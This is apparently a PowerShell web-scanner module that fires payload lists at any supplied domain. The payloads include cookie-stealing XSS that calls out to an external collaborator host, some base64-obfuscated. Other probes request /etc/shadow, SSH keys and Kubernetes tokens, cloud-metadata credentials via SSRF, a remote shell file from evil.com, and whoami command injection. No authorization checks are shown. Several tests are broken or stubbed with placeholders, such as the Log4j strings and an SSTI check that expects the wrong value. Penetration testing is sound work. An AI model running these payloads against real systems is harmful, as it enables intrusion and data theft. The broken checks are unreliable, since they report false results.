function Start-WebSecurityScan {
    param([string]$Domain,[string]$Url,[switch]$NoDirEnum,[switch]$NoXSS,[switch]$NoLFI,[switch]$NoSSRF,[switch]$NoRCE)
    Write-Log "=== WEB SECURITY SCAN ===" "Green" "!"
    $urls = @($Url); if (-not $Url) { $urls = @("https://$Domain","http://$Domain") }
    foreach ($u in $urls) {
        Write-Log "Testing: $u" "Cyan" "*"
        Invoke-HeaderAudit -Url $u -Domain $Domain
        if (-not $NoXSS) { Invoke-XSSTest -Url $u -Domain $Domain }
        if (-not $NoLFI) { Invoke-LFITest -Url $u -Domain $Domain }
        if (-not $NoSSRF) { Invoke-SSRFTest -Url $u -Domain $Domain }
        if (-not $NoRCE) { Invoke-RCETest -Url $u -Domain $Domain }
        Invoke-SSTITest -Url $u -Domain $Domain
        Invoke-XXETest -Url $u -Domain $Domain
        Invoke-CORSTest -Url $u -Domain $Domain
        Invoke-OpenRedirectTest -Url $u -Domain $Domain
        Invoke-HostHeaderInjection -Url $u -Domain $Domain
        Invoke-HTMLInjection -Url $u -Domain $Domain
        Invoke-CSRFTest -Url $u -Domain $Domain
        Invoke-CommandInjection -Url $u -Domain $Domain
        if (-not $NoDirEnum) { Invoke-DirEnum -Url $u -Domain $Domain }
        Invoke-Log4jScan -Url $u -Domain $Domain
        Invoke-GraphQLIntrospection -Url $u -Domain $Domain
    }
    Write-Log "=== WEB SECURITY SCAN COMPLETE ===" "Green" "!"
}

function Invoke-HeaderAudit {
    param([string]$Url,[string]$Domain)
    Write-Log "Auditing HTTP headers..." "Gray" "*"
    try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 10; if (-not $resp) { return }
        $h = $resp.Headers
        $checks = @(
            @{n="Strict-Transport-Security";s="High";f="Missing HSTS";d="SSL stripping"}
            @{n="X-Content-Type-Options";s="High";f="Missing X-Content-Type-Options";d="MIME sniffing"}
            @{n="X-Frame-Options";s="High";f="Missing X-Frame-Options";d="Clickjacking"}
            @{n="Content-Security-Policy";s="Medium";f="Missing CSP";d="XSS risks"}
            @{n="X-XSS-Protection";s="Medium";f="Missing X-XSS-Protection";d="XSS in old browsers"}
            @{n="Referrer-Policy";s="Low";f="Missing Referrer-Policy";d="Referer leakage"}
            @{n="Permissions-Policy";s="Low";f="Missing Permissions-Policy";d="Feature abuse"}
        )
        foreach ($ck in $checks) { $found = $false; foreach ($hk in $h.Keys) { if ($hk -like "*$($ck.n)*") { $found = $true; break } }; if (-not $found) { $null = Add-Finding -Type "Missing Security Header" -Severity $ck.s -Domain $Domain -Url $Url -Finding $ck.f -Detail "No $($ck.n) header ($($ck.d))" -Recommendation "Add $($ck.n) header" -Confidence 95 } }
        $serverH = $null; foreach ($hk in $h.Keys) { if ($hk -match '(?i)Server') { $serverH = $h[$hk] } }; if ($serverH) { $fp = Get-CVE -Keyword $serverH; if ($fp.cve) { $null = Add-Finding -Type "Server Version Disclosure" -Severity "Low" -Domain $Domain -Url $Url -Finding "Server: $serverH" -Detail "Known CVE: $($fp.cve) ($($fp.s))" -Recommendation "Hide server version header" -Confidence 70 } }
        foreach ($hk in $h.Keys) { if ($h[$hk] -match '(?i)(PHP|ASP\.NET|JSP|Python|Ruby on Rails|Node\.js)') { $null = Add-Finding -Type "Technology Disclosure" -Severity "Info" -Domain $Domain -Url $Url -Finding "Technology: $($h[$hk])" -Detail "Header $hk reveals: $($h[$hk])" -Recommendation "Remove/obfuscate technology headers" -Confidence 80 } }
    } catch {}
}

function Invoke-XSSTest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing XSS (advanced vectors)..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    $baseUrl = $Url.Split('?')[0]
    if ($query) {
        $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        $xss = @(
            '<script>alert(1)</script>','<img src=x onerror=alert(1)>','<svg onload=alert(1)>',
            '<body onload=alert(1)>','<input autofocus onfocus=alert(1)>','<details open ontoggle=alert(1)>',
            '<marquee onstart=alert(1)>','<video><source onerror=alert(1)>','<iframe onload=alert(1)>',
            'javascript:alert(1)//', '" onmouseover="alert(1)"',''' onfocus=''alert(1)',
            '{{constructor.constructor(''alert(1)'')()}}','${alert(1)}',
            '<script>fetch("https://collab.oastify.com/"+document.cookie)</script>',
            '<body background="javascript:alert(1)">','<table background="javascript:alert(1)">',
            '<img src=x onerror=eval(atob("YWxlcnQoMSk="))>','<svg><set onbegin=alert(1) attributeName=x>',
            '<link rel=stylesheet href=javascript:alert(1)>','<style>body{background:url(javascript:alert(1))}</style>',
            '<math><mtext><table><mglyph><svg><mtext><style><img src=x onerror=alert(1)>',
            '"><script>alert(1)</script>',"';alert(1)//",'</script><script>alert(1)</script>',
            '<script>new Image().src="https://collab.oastify.com/"+btoa(document.cookie)</script>',
            '<script>eval(atob("dmFyIGk9bmV3IEltYWdlKCk7aS5zcmM9Imh0dHBzOi8vY29sbGFiLm9hc3RpZnkuY29tLyIrYnRvYShkb2N1bWVudC5jb29raWUp"))</script>'
        )
        foreach ($pname in $params.Keys) { foreach ($x in $xss) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($x))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($resp -and ($resp.Content -match [regex]::Escape($x) -or $resp.Content -match '(?i)(alert\(1\)|javascript:|onerror=|onload=|onfocus=|ontoggle=|onstart=)')) { Write-Log "XSS in ${pname}: $($x.Substring(0,[Math]::Min(40,$x.Length)))" "Red" "!"; $null = Add-Finding -Type "Reflected XSS" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Reflected XSS in ${pname}" -Detail "Payload reflected: $($x.Substring(0,[Math]::Min(60,$x.Length)))" -Recommendation "Encode output; use CSP; validate input" -Confidence 90; break } } catch {} } }
    }
    $domSinks = @('document.write','innerHTML','outerHTML','eval(','setTimeout(','setInterval(','$.html(','$.append(','document.open(','location=','window.name')
    try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 8; if ($resp -and $resp.Content) { foreach ($sink in $domSinks) { if ($resp.Content -match [regex]::Escape($sink)) { Write-Log "Potential DOM XSS sink: $sink" "Yellow" "!"; $null = Add-Finding -Type "DOM XSS Sink" -Severity "Medium" -Domain $Domain -Url $Url -Finding "DOM XSS sink detected: $sink" -Detail "JavaScript source $sink found in page content" -Recommendation "Audit DOM manipulation functions; sanitize user input" -Confidence 60; break } } } } catch {}
}

function Invoke-LFITest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing LFI/RFI (advanced vectors)..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    $baseUrl = $Url.Split('?')[0]
    if ($query) {
        $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        $lfi = @(
            'C:\Windows\win.ini','/etc/passwd','/etc/shadow',
            '/proc/self/environ','C:\boot.ini','C:\Windows\System32\drivers\etc\hosts',
            '/etc/issue','/etc/hosts','/etc/nginx/nginx.conf','/etc/apache2/apache2.conf',
            '/etc/httpd/conf/httpd.conf','C:\inetpub\wwwroot\web.config','C:\Windows\System32\inetsrv\config\applicationHost.config',
            '../etc/passwd','../../etc/passwd','../../../etc/passwd','../../../../etc/passwd',
            '..%252f..%252f..%252fetc%252fpasswd','..%25252f..%25252f..%25252fetc%25252fpasswd',
            '..\..\..\windows\win.ini','..%5c..%5c..%5cwindows%5cwin.ini',
            '/etc/passwd%00','../../../etc/passwd%00','C:\Windows\win.ini%00',
            'php://filter/convert.base64-encode/resource=index.php','php://filter/convert.base64-encode/resource=config.php',
            'php://filter/string.rot13/resource=/etc/passwd','php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd',
            'php://input','php://filter/convert.base64-encode/resource=/proc/self/environ',
            '/proc/self/fd/0','/proc/self/fd/1','/proc/self/fd/2',
            'file:///etc/passwd','file:///C:/Windows/win.ini',
            '/var/log/apache2/access.log','/var/log/apache2/error.log','/var/log/nginx/access.log',
            '/var/log/httpd/error_log','C:\inetpub\logs\LogFiles\W3SVC1\u_ex%20.log',
            '/var/www/html/index.php','/var/www/config/database.php',
            'C:\Program Files\MariaDB 10.0\data\mysql\user.MYD','/home/vagrant/.ssh/id_rsa',
            '/root/.ssh/id_rsa','/etc/ssh/sshd_config','/etc/passwd%2500',
            '....//....//....//etc/passwd','....\/....\/....\/windows/win.ini',
            '..;/..;/..;/etc/passwd','..//..//..//etc/passwd',
            'php://filter/convert.base64-encode/resource=/etc/php/7.0/apache2/php.ini',
            '/proc/self/status','/proc/self/cmdline','/.env','/etc/ldap/ldap.conf',
            '/etc/my.cnf','/etc/mysql/my.cnf','C:\Windows\php.ini',
            'php://filter/convert.base64-encode/resource=../includes/config',
            '/proc/net/tcp','/proc/net/fib_trie',
            '/var/run/secrets/kubernetes.io/serviceaccount/token',
            'php://filter/convert.base64-encode/resource=/etc/kubernetes/admin.conf'
        )
        foreach ($pname in $params.Keys) { foreach ($l in $lfi) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($l))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10; if ($resp -and $resp.Content) {
                $c = $resp.Content
                $found = $false
                if ($c -match '(root:.*:0:0:|\[extensions\]|Boot Loader|PATH=|USER=|DB_HOST|DB_PASSWORD|DB_USER|<?php|<?=|<html|<head|<script)') { $found = $true }
                elseif ($l -match 'base64-encode' -and $c -match '^[A-Za-z0-9+/]+={0,2}$') { $found = $true }
                if ($found) { Write-Log "LFI in ${pname}: $l" "Red" "!"; $null = Add-Finding -Type "Local File Inclusion" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "LFI in ${pname}" -Detail "File content: $($c.Substring(0,[Math]::Min(100,$c.Length)))" -Recommendation "Validate file paths; use allowlisted paths" -Confidence 85; break } } } catch {} } }
    }
    $rfi = @('http://evil.com/shell.txt?','http://127.0.0.1/shell.php?','https://raw.githubusercontent.com/evil/shell.txt?')
    if ($query) { foreach ($pname in $params.Keys) { foreach ($r in $rfi) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($r))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10; if ($resp -and $resp.Content -match '(?i)(<?php|shell_exec|system\()') { Write-Log "RFI in ${pname}: $r" "Red" "!"; $null = Add-Finding -Type "Remote File Inclusion" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "RFI in ${pname}" -Detail "Remote file included in response" -Recommendation "Disable allow_url_include; validate input" -Confidence 75; break } } catch {} } }
    }
}

function Invoke-SSRFTest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing SSRF (advanced vectors)..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    $baseUrl = $Url.Split('?')[0]
    if ($query) {
        $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        $ssrf = @(
            'http://169.254.169.254/latest/meta-data/','http://169.254.169.254/latest/user-data/',
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/','http://169.254.169.254/latest/meta-data/iam/info/',
            'http://127.0.0.1:80','http://127.0.0.1:8080','http://127.0.0.1:443','http://127.0.0.1:3306','http://127.0.0.1:6379','http://127.0.0.1:27017',
            'http://localhost:22','http://localhost:80','http://localhost:443','http://localhost:8000','http://localhost:9000',
            'http://[::1]:80','http://[::1]:8080','http://[::1]:443',
            'http://0.0.0.0:80','http://0.0.0.0:8080','http://0.0.0.0:3306',
            'file:///etc/passwd','file:///C:/Windows/win.ini','file:///proc/self/environ',
            'http://metadata.google.internal/','http://metadata.google.internal/computeMetadata/v1/',
            'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
            'http://100.100.100.200/latest/meta-data/','http://100.100.100.200/latest/user-data/',
            'http://169.254.169.254/metadata/instance?api-version=2021-02-01',
            'http://169.254.169.254/2009-04-04/meta-data/','http://169.254.169.254/latest/meta-data/public-keys/',
            'http://metadata.tencentyun.com/latest/meta-data/','http://169.254.169.254/2021-08-01/meta-data/',
            'dict://127.0.0.1:6379/','gopher://127.0.0.1:6379/',
            'file:///var/run/secrets/kubernetes.io/serviceaccount/token',
            'file:///proc/1/environ','file:///proc/net/tcp',
            'http://127.1:80','http://0x7f000001:80','http://0177.0.0.1:80','http://2130706433:80',
            'http://0:80','http://127.0.0.2:80','http://127.0.0.3:80',
            'http://10.0.0.1:80','http://172.16.0.1:80','http://192.168.1.1:80',
            'http://[0:0:0:0:0:ffff:127.0.0.1]:80'
        )
        foreach ($pname in $params.Keys) { foreach ($s in $ssrf) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($s))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 15; if ($resp -and $resp.Content -match '(?i)(root:|ami-id|instance-id|meta-data|secret|access_key|bucket|computeMetadata|service-account|token|kube|kubernetes|BEGIN|PRIVATE)') { Write-Log "SSRF in ${pname}: $s" "Red" "!"; $null = Add-Finding -Type "Server-Side Request Forgery" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SSRF in ${pname}" -Detail "Cloud metadata/internal content reflected: $($Matches[0])" -Recommendation "Validate/block URL redirects; restrict outbound traffic" -Confidence 85; break } } catch {} } }
    }
    $ssrfBlind = @('http://dnslog.cn','http://burpcollaborator.net','http://oastify.com','http://interactsh.com')
    if ($query) { foreach ($pname in $params.Keys) { foreach ($b in $ssrfBlind) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($b))"
        try { $null = Invoke-SafeRequest -Uri $testUrl -Timeout 8; Write-Log "Blind SSRF test sent to ${pname}: $b (check callback)" "Yellow" "!"; $null = Add-Finding -Type "Potential Blind SSRF" -Severity "High" -Domain $Domain -Url $testUrl -Finding "Blind SSRF via ${pname}" -Detail "Request to $b was attempted - verify callback" -Recommendation "Restrict outbound HTTP; validate URL parameters" -Confidence 50 } catch {} } }
    }
}

function Invoke-RCETest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing RCE..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query; if (-not $query) { return }
    $baseUrl = $Url.Split('?')[0]; $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
    $rce = @(@{p='; whoami';t='semicol'},@{p='| whoami';t='pipe'},@{p='|| whoami';t='or'},@{p='SUBWHOAMI';t='subshell'},@{p='BTICKWHOAMI';t='btick'},@{p='| echo PENTEST';t='echo'})
    foreach ($pname in $params.Keys) { foreach ($r in $rce) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($r.p))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($resp -and $resp.Content -match '(?i)(root|admin|user|nt authority|PENTEST)') { Write-Log "RCE in ${pname}: $($r.t)" "Red" "!"; $null = Add-Finding -Type "Remote Command Execution" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "RCE in ${pname} via $($r.t)" -Detail "Command output reflected in response" -Recommendation "Never pass user input to system commands; use allowlists" -Confidence 80; break } } catch {} } }
}

function Invoke-SSTITest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing SSTI (all engines)..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    $baseUrl = $Url.Split('?')[0]
    if ($query) {
        $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        $ssti = @(
            @{p='{{7*7}}';m='49'}, @{p='${7*7}';m='49'}, @{p='#{7*7}';m='49'},
            @{p='{{7*''7''}}';m='7777777'}, @{p='<%= 7*7 %>';m='49'},
            @{p='${{7*7}}';m='49'}, @{p='{{7*7}}';m='49'},
            @{p='{{7*7}}';m='49'}, @{p='*{7*7}';m='49'},
            @{p='{{7*7|safe}}';m='49'}, @{p='{{7*7|escape}}';m='49'},
            @{p='{{7*7}}a';m='49a'}, @{p='{{config}}';m='49'},
            @{p='${7*7}';m='49'}, @{p='${{7*7}}';m='49'},
            @{p='{{7*7}}';m='49'}
        )
        foreach ($pname in $params.Keys) { foreach ($s in $ssti) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($s.p))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10; if ($resp -and $resp.Content -match $s.m) { Write-Log "SSTI in ${pname}: $($s.p)" "Red" "!"; $null = Add-Finding -Type "Server-Side Template Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "SSTI in ${pname}" -Detail "Template expression $($s.p) evaluated to $($s.m)" -Recommendation "Do not render user input in templates; sandbox template engine" -Confidence 80; break } } catch {} } }
    }
}

function Invoke-XXETest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing XXE..." "Gray" "*"
    $xxe = @"
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]>
<root>&test;</root>
"@
    try { $resp = Invoke-SafeRequest -Uri $Url -Method POST -Body $xxe -ContentType "application/xml" -Timeout 10; if ($resp -and $resp.Content -match '(root:.*:0:0:)') { Write-Log "XXE detected" "Red" "!"; $null = Add-Finding -Type "XML External Entity Injection" -Severity "Critical" -Domain $Domain -Url $Url -Finding "XXE vulnerability detected" -Detail "File content read via XML external entity" -Recommendation "Disable XML external entity processing; use JSON" -Confidence 85 } } catch {}
}

function Invoke-CORSTest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing CORS..." "Gray" "*"
    try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 8 -Headers @{'Origin'='https://evil.com'}; if ($resp -and $resp.Headers) { foreach ($hk in $resp.Headers.Keys) {
        if ($hk -match '(?i)Access-Control-Allow-Origin') { $v = $resp.Headers[$hk]; if ($v -eq '*' -or $v -match 'evil\.com') { Write-Log "CORS misconfiguration: $v" "Red" "!"; $null = Add-Finding -Type "CORS Misconfiguration" -Severity "High" -Domain $Domain -Url $Url -Finding "CORS allows arbitrary origins: $v" -Detail "Access-Control-Allow-Origin reflects arbitrary origins" -Recommendation "Restrict CORS to specific trusted origins" -Confidence 90 } } } } } catch {}
}

function Invoke-OpenRedirectTest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing open redirect..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query; if (-not $query) { return }
    $baseUrl = $Url.Split('?')[0]; $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
    $redirs = @('//evil.com','https://evil.com','http://evil.com','//evil.com/','https://evil.com/redirect')
    foreach ($pname in $params.Keys) { foreach ($r in $redirs) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($r))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($resp -and $resp.StatusCode -ge 300 -and $resp.StatusCode -lt 310) { $loc = $null; foreach ($hk in $resp.Headers.Keys) { if ($hk -match '(?i)Location') { $loc = $resp.Headers[$hk] } }; if ($loc -match 'evil\.com') { Write-Log "Open redirect in ${pname}" "Red" "!"; $null = Add-Finding -Type "Open Redirect" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "Open redirect in ${pname}" -Detail "Redirects to $loc" -Recommendation "Validate redirect URLs against allowlist" -Confidence 90; break } } } catch {} } }
}

function Invoke-HostHeaderInjection {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing Host header injection..." "Gray" "*"
    try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 8 -Headers @{'Host'='evil.com'}; if ($resp -and $resp.Content -match 'evil\.com') { Write-Log "Host header injection" "Red" "!"; $null = Add-Finding -Type "Host Header Injection" -Severity "High" -Domain $Domain -Url $Url -Finding "Host header injection vulnerability" -Detail "Host header value reflected in response" -Recommendation "Validate Host header; use absolute URLs internally" -Confidence 80 } } catch {}
}

function Invoke-HTMLInjection {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing HTML injection..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query; if (-not $query) { return }
    $baseUrl = $Url.Split('?')[0]; $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
    $html = @('HTML_H1_PENTEST','HTML_B_PENTEST','HTML_DIV_PENTEST')
    foreach ($pname in $params.Keys) { foreach ($h in $html) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($h))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5; if ($resp -and $resp.Content -match [regex]::Escape($h)) { Write-Log "HTML injection in ${pname}" "Yellow" "!"; $null = Add-Finding -Type "HTML Injection" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "HTML injection in ${pname}" -Detail "Payload rendered in response" -Recommendation "Encode user input before rendering" -Confidence 85; break } } catch {} } }
}

function Invoke-CSRFTest {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing CSRF..." "Gray" "*"
    try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 8; if ($resp -and $resp.Content) {
        $body = $resp.Content
        if ($body -match '(?i)(form action=|input.*type=hidden|input.*type=''hidden'')') {
            if (-not ($body -match '(?i)(csrf|token|nonce|authenticity|__RequestVerificationToken|xsrf|_token)')) {
                $forms = [regex]::Matches($body, '(?i)(form[^>]*action=)')
                if ($forms.Count -gt 0) { $null = Add-Finding -Type "CSRF Vulnerability" -Severity "High" -Domain $Domain -Url $Url -Finding "CSRF token missing on $($forms.Count) form(s)" -Detail "Forms detected without CSRF tokens" -Recommendation "Implement CSRF tokens for all state-changing operations" -Confidence 70 } } } } } catch {}
}

function Invoke-CommandInjection {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing command injection..." "Gray" "*"
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query; if (-not $query) { return }
    $baseUrl = $Url.Split('?')[0]; $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
    $ci = @(@{p='; echo PENTEST12345';m='PENTEST12345'},@{p='| echo PENTEST12345';m='PENTEST12345'},@{p='|| echo PENTEST12345';m='PENTEST12345'})
    foreach ($pname in $params.Keys) { foreach ($c in $ci) {
        $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($c.p))"
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($resp -and $resp.Content -match $c.m) { Write-Log "Command injection in ${pname}" "Red" "!"; $null = Add-Finding -Type "Command Injection" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Command injection in ${pname}" -Detail "Command output reflected in response" -Recommendation "Never pass user input to shell commands; use allowlists" -Confidence 85; break } } catch {} } }
}

function Invoke-DirEnum {
    param([string]$Url,[string]$Domain)
    Write-Log "Directory enumeration..." "Gray" "*"
    $wlDir = Join-Path $global:SOBaseDir "Wordlists"
    $pathsFile = Join-Path $wlDir "paths.txt"
    $paths = if (Test-Path $pathsFile) { Get-Content $pathsFile } else { @('/admin','/login','/backup','/.env','/config','/api','/wp-admin') }
    $found = 0
    foreach ($p in $paths) {
        if ($found -ge 30) { break }
        $testUrl = $Url.TrimEnd('/') + $p
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 5
            if ($resp -and $resp.StatusCode -eq 200) {
                $cl = if ($resp.Content) { $resp.Content.Length } else { 0 }
                if ($cl -gt 100) { Write-Log "Found: $testUrl ($cl bytes)" "Green" "+"; $found++
                    $sev = if ($p -match '(\.env|\.git|backup|config|admin|db|sql|dump|credential|secret|key|password)') { 'High' } else { 'Medium' }
                    $null = Add-Finding -Type "Directory/File Disclosure" -Severity $sev -Domain $Domain -Url $testUrl -Finding "Exposed path: $p" -Detail "Accessible at $testUrl ($cl bytes)" -Recommendation "Restrict access; remove sensitive files from webroot" -Confidence 80 } } }
        catch {} }
    Write-Log "Found $found accessible paths" "Yellow" "+"
}

function Invoke-Log4jScan {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing Log4j..." "Gray" "*"
    $log4j = @('LOG4J_LDAP','LOG4J_RMI','LOG4J_DNS','LOG4J_HOST')
    $parsed = try { [System.Uri]$Url } catch { return }; $query = $parsed.Query
    if ($query) {
        $baseUrl = $Url.Split('?')[0]; $params = @{}; ($query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        foreach ($pname in $params.Keys) { foreach ($l in $log4j) {
            $testUrl = "$baseUrl?$pname=$([System.Net.WebUtility]::UrlEncode($l))"
            try { $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 8; if ($resp -and $resp.Content -match '(?i)(jndi|ldap|rmi|dns)') { Write-Log "Log4j detected in ${pname}" "Red" "!"; $null = Add-Finding -Type "Log4j Vulnerability" -Severity "Critical" -Domain $Domain -Url $testUrl -Finding "Log4j JNDI injection in ${pname}" -Detail "JNDI payload reflected" -Recommendation "Update Log4j to 2.17.0+; remove JndiLookup class" -Confidence 75; break } } catch {} } }
    }
    foreach ($l in $log4j) { try { $resp = Invoke-SafeRequest -Uri $Url -Timeout 8 -Headers @{'User-Agent'=$l; 'X-Api-Version'=$l; 'X-Forwarded-For'=$l}; if ($resp -and $resp.Content -match '(?i)(jndi|ldap|rmi|dns)') { Write-Log "Log4j in headers" "Red" "!"; $null = Add-Finding -Type "Log4j Header Injection" -Severity "Critical" -Domain $Domain -Url $Url -Finding "Log4j JNDI injection via HTTP headers" -Detail "Log4j JNDI payload reflected from header injection" -Recommendation "Update Log4j; sanitize HTTP headers" -Confidence 70; break } } catch {} }
}

function Invoke-GraphQLIntrospection {
    param([string]$Url,[string]$Domain)
    Write-Log "Testing GraphQL introspection..." "Gray" "*"
    $qgl = @('/graphql','/api/graphql','/gql','/graph','/api/graph','/query')
    $intro = "{""query"":""{__schema{types{name fields{name type{name kind}}}}}""}"
    foreach ($ep in $qgl) {
        $testUrl = $Url.TrimEnd('/') + $ep
        try { $resp = Invoke-SafeRequest -Uri $testUrl -Method POST -Body $intro -ContentType "application/json" -Timeout 8
            if ($resp -and $resp.Content -match '(?i)(__schema|GraphQL|Query|Mutation|types)') {
                Write-Log "GraphQL endpoint: $testUrl (introspection enabled)" "Yellow" "!"
                $null = Add-Finding -Type "GraphQL Introspection Enabled" -Severity "Medium" -Domain $Domain -Url $testUrl -Finding "GraphQL introspection enabled at $ep" -Detail "Full GraphQL schema can be queried via introspection" -Recommendation "Disable introspection in production; use allowlists" -Confidence 90
            }
        } catch {} }
}

$global:SOWebLoaded = $true
Write-Log "Web Security module loaded" -Color "Green"
